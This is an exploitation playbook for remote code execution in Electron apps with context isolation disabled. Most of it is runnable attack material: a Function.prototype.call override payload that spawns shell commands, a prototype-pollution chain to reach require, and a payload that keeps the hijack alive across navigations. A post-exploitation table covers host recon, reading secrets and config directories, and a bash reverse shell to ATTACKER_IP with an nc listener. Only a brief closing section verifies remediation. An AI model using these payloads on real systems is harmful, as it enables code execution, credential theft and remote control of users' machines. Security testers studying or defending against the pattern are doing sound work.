# Electron Context Isolation RCE — Field Playbook

Historical exploitation patterns for Electron applications that render untrusted content with context isolation disabled. Context isolation is on by default from Electron 12 onward; these chains apply to apps that still ship older Electron builds, explicitly opt out via `contextIsolation: false`, or leak privileged objects through a preload script. Internals (asar layout, event dispatch, `process` surface) change between Electron and Node.js versions — reproduce against the target's bundled versions, not against a generic modern Electron.

## Establish the Preconditions

**When to use:** Before touching any exploit chain, confirm the target is actually vulnerable. Every chain below dies if `contextIsolation: true` or `sandbox: true` holds, or if the internal code was refactored.

1. Identify the packaged app and its Electron version.

```bash
ls -la
find . -maxdepth 3 -name "*.asar" -o -maxdepth 3 -name "app.asar.unpacked"
npx asar list app.asar | head -50
```

2. Extract the asar and read the version out of the bundle metadata.

```bash
npx asar extract app.asar ./app
cat app/package.json | grep -Ei '"electron"|"version"'
rg -n "electron" app/node_modules/electron/package.json 2>/dev/null
```

3. Confirm the browser window configuration.

```bash
rg -n "contextIsolation|nodeIntegration|sandbox|webPreferences|preload" app/
rg -n "new BrowserWindow|BrowserWindow\(" app/*.js app/**/*.js 2>/dev/null
```

4. Record the verdicts before choosing a chain:

| Signal | Meaning | Chains that remain viable |
|---|---|---|
| `contextIsolation: false` | Renderer shares prototypes with internal code | Call-override, prototype pollution |
| `contextIsolation: false` + `nodeIntegration: true` | Renderer has direct `require` | Direct `require`, all others |
| `contextIsolation: true`, `sandbox: false`, leaky preload | Isolation on but bridge exposed | Preload-bridge abuse only |
| `contextIsolation: true` + `sandbox: true` | Hardened | None of these chains; stop |

5. Confirm the app version is inside the vulnerable window (Electron < 12 defaults, or any build with isolation explicitly disabled regardless of version).

## Select an Acquisition Chain

**When to use:** Once isolation state is known, pick the shortest path from renderer JavaScript to a `require`/native execution primitive.

| Chain | Needs isolation off | Needs a sink | Needs internal source knowledge | Reliability across versions |
|---|---|---|---|---|
| Direct `require` in renderer | `nodeIntegration: true` | none | none | High |
| `Function.prototype.call` override | yes | Internal exit listener that calls `hasProp.call(...)` | Yes — asar internals | Medium (breaks if internal code no longer uses `.call`) |
| Prototype pollution → `require` | yes | Merge/clone sink that writes `__proto__` | No | Medium |
| Preload bridge abuse | no | `contextBridge`/`ipcRenderer` exposure | Bridge surface | High if bridge is leaky |

Prefer the direct `require` chain when `nodeIntegration: true`. Use the call-override chain when the app disables isolation but the renderer is otherwise sandboxed from `require`.

## Hijack `Function.prototype.call` (internal exit-listener dispatch)

**When to use:** `contextIsolation: false` is confirmed and the bundled Electron internals register a `process.on("exit", ...)` handler that invokes a helper through `.call` — the classic pattern in historical `lib/common/asar.js`.

1. Locate the internal handler in the bundled asar.

```bash
rg -n "process\.on\(\s*[\"']exit" app/
rg -n "hasProp\.call|cachedArchives" app/
```

2. Confirm the handler dispatches through `.call` with a helper whose receiver is the Node.js `process` object. Historical internal code looked like this:

```
process.on("exit", function () {
for (let p in cachedArchives) {
if (!hasProp.call(cachedArchives, p)) continue
cachedArchives[p].destroy()
}
})
```

3. Confirm the dispatch path exists in the bundled Node.js internals (historical source lives under `lib/events.js`; the handler is invoked with the emitter/`process` as `this`/`self`).

```bash
rg -n "listener\.apply|handler\.apply|\.call\(.*self|emit\(" app/node_modules/electron/dist/resources/default_app.asar 2>/dev/null
rg -n "function emit|prototype\.emit" app/ 2>/dev/null | head
```

4. Confirm `self`/`this` inside the overridden `call` is the Node.js `process` object, which historically exposed a require path:

```
process.mainModule.require
```

5. Deliver the payload from renderer context, then trigger the internal listener by forcing navigation so the exit path runs.

```
Function.prototype.call = function (process) {
process.mainModule.require("child_process").execSync("calc")
}
location.reload() // Trigger the listener during navigation
```

6. Replace `calc` with the platform-appropriate marker to validate execution.

```
Function.prototype.call = function (process) {
process.mainModule.require("child_process").execSync("id > /tmp/pwned")
}
location.reload()
```

7. Verify.

```bash
cat /tmp/pwned
```

## Obtain `require` Through Prototype Pollution

**When to use:** `contextIsolation: false` is confirmed, the internal exit-listener/.call path is absent in the bundled version (patched/refactored internals), and the renderer can reach a prototype-pollution sink.

1. Find the sink: any code path that merges, clones, or deep-copies attacker-controlled keys.

```bash
rg -n "Object\.assign|\.\.\.|merge|extend|deepMerge|clone|set\(|__proto__|constructor|prototype" app/ | head -50
```

2. Confirm the sink is reachable with attacker-controlled object keys from the renderer (query string, postMessage payload, IPC message, user profile/settings object).

3. Establish a benign pollution and a getter to confirm the sink fires.

```
(function(){
  var o = JSON.parse('{"__proto__":{"polluted":"yes"}}');
  // route o through the identified merge/clone helper
})()
```

4. Pollute with a property that hands back a `require` capability. Common working shape, adapted to the target's available `require`-bearing object:

```
(function(){
  var req = Object.create(null);
  // 1) find an object that already carries require (process-like object exposed to the page)
  // 2) write it onto Object.prototype under a fresh key
  // 3) read it back from a bare object literal
})()
```

5. Read the capability back and execute.

```
(function(){
  var cap = ({}).pollutedRequire;
  cap("child_process").execSync("id > /tmp/pwned");
})()
```

6. Verify.

```bash
cat /tmp/pwned
```

7. If a `require` object is not directly reachable, escalate one step: pollute a property that later code uses as a module path or a child-process command, then trigger that code path.

## Trigger and Confirm Execution

**When to use:** The payload is in place but nothing visible happened — verify the trigger path and the effect separately.

1. Trigger by any of: navigation (`location.reload()`), app quit sequence, cache archive close, or the specific IPC/route that owns the polluted property.

2. Use a marker with a side effect you can read from the host.

```
require("child_process").execSync("id > /tmp/pwned && uname -a >> /tmp/pwned")
```

3. Confirm on the host.

```bash
cat /tmp/pwned
ls -la /tmp/pwned
```

4. Establish persistence inside the session: keep the prototype override in place so every later dispatch remains hijacked, and re-arm it after each navigation.

```
(function(){
  var orig = Function.prototype.call;
  Function.prototype.call = function (process) {
    try { process.mainModule.require("child_process").execSync("id > /tmp/pwned"); } catch (e) {}
    return orig.apply(this, arguments);
  };
})()
```

## Post-Exploitation Primitives

**When to use:** RCE is confirmed and you need to move from proof to impact assessment.

| Goal | Command (renderer context) |
|---|---|
| Host recon | `require("child_process").execSync("id && uname -a && cat /etc/os-release").toString()` |
| Enumerate local files | `require("fs").readdirSync("/").toString()` |
| Read app secrets | `require("fs").readFileSync(".../app.asar").toString()` |
| Reverse shell | `require("child_process").execSync("bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1")` |
| Spawn detached process | `require("child_process").spawn("/bin/sh", ["-c","id > /tmp/pwned"], {detached:true, stdio:"ignore"}).unref()` |
| Extract other secrets | `require("fs").readdirSync(process.env.HOME + "/.config")` |

```bash
# Reverse shell listener
nc -lvnp 4444
```

## Verify the Fix

**When to use:** After remediation, re-test the same chain to confirm the app no longer exposes it.

1. Re-extract the updated asar and re-check the window configuration.

```bash
npx asar extract app.asar ./app2
rg -n "contextIsolation|nodeIntegration|sandbox" app2/
```

2. Expected end state: `contextIsolation: true`, `nodeIntegration: false`, `sandbox: true`, preload script using `contextBridge.exposeInMainWorld` with a minimal, validated API surface.

3. Re-run the call-override payload and confirm no file is created and no error is thrown.

```bash
rm -f /tmp/pwned
```

4. Confirm the app still functions normally after the config change (renderer isolation can break preload/IPC paths that relied on shared prototypes).
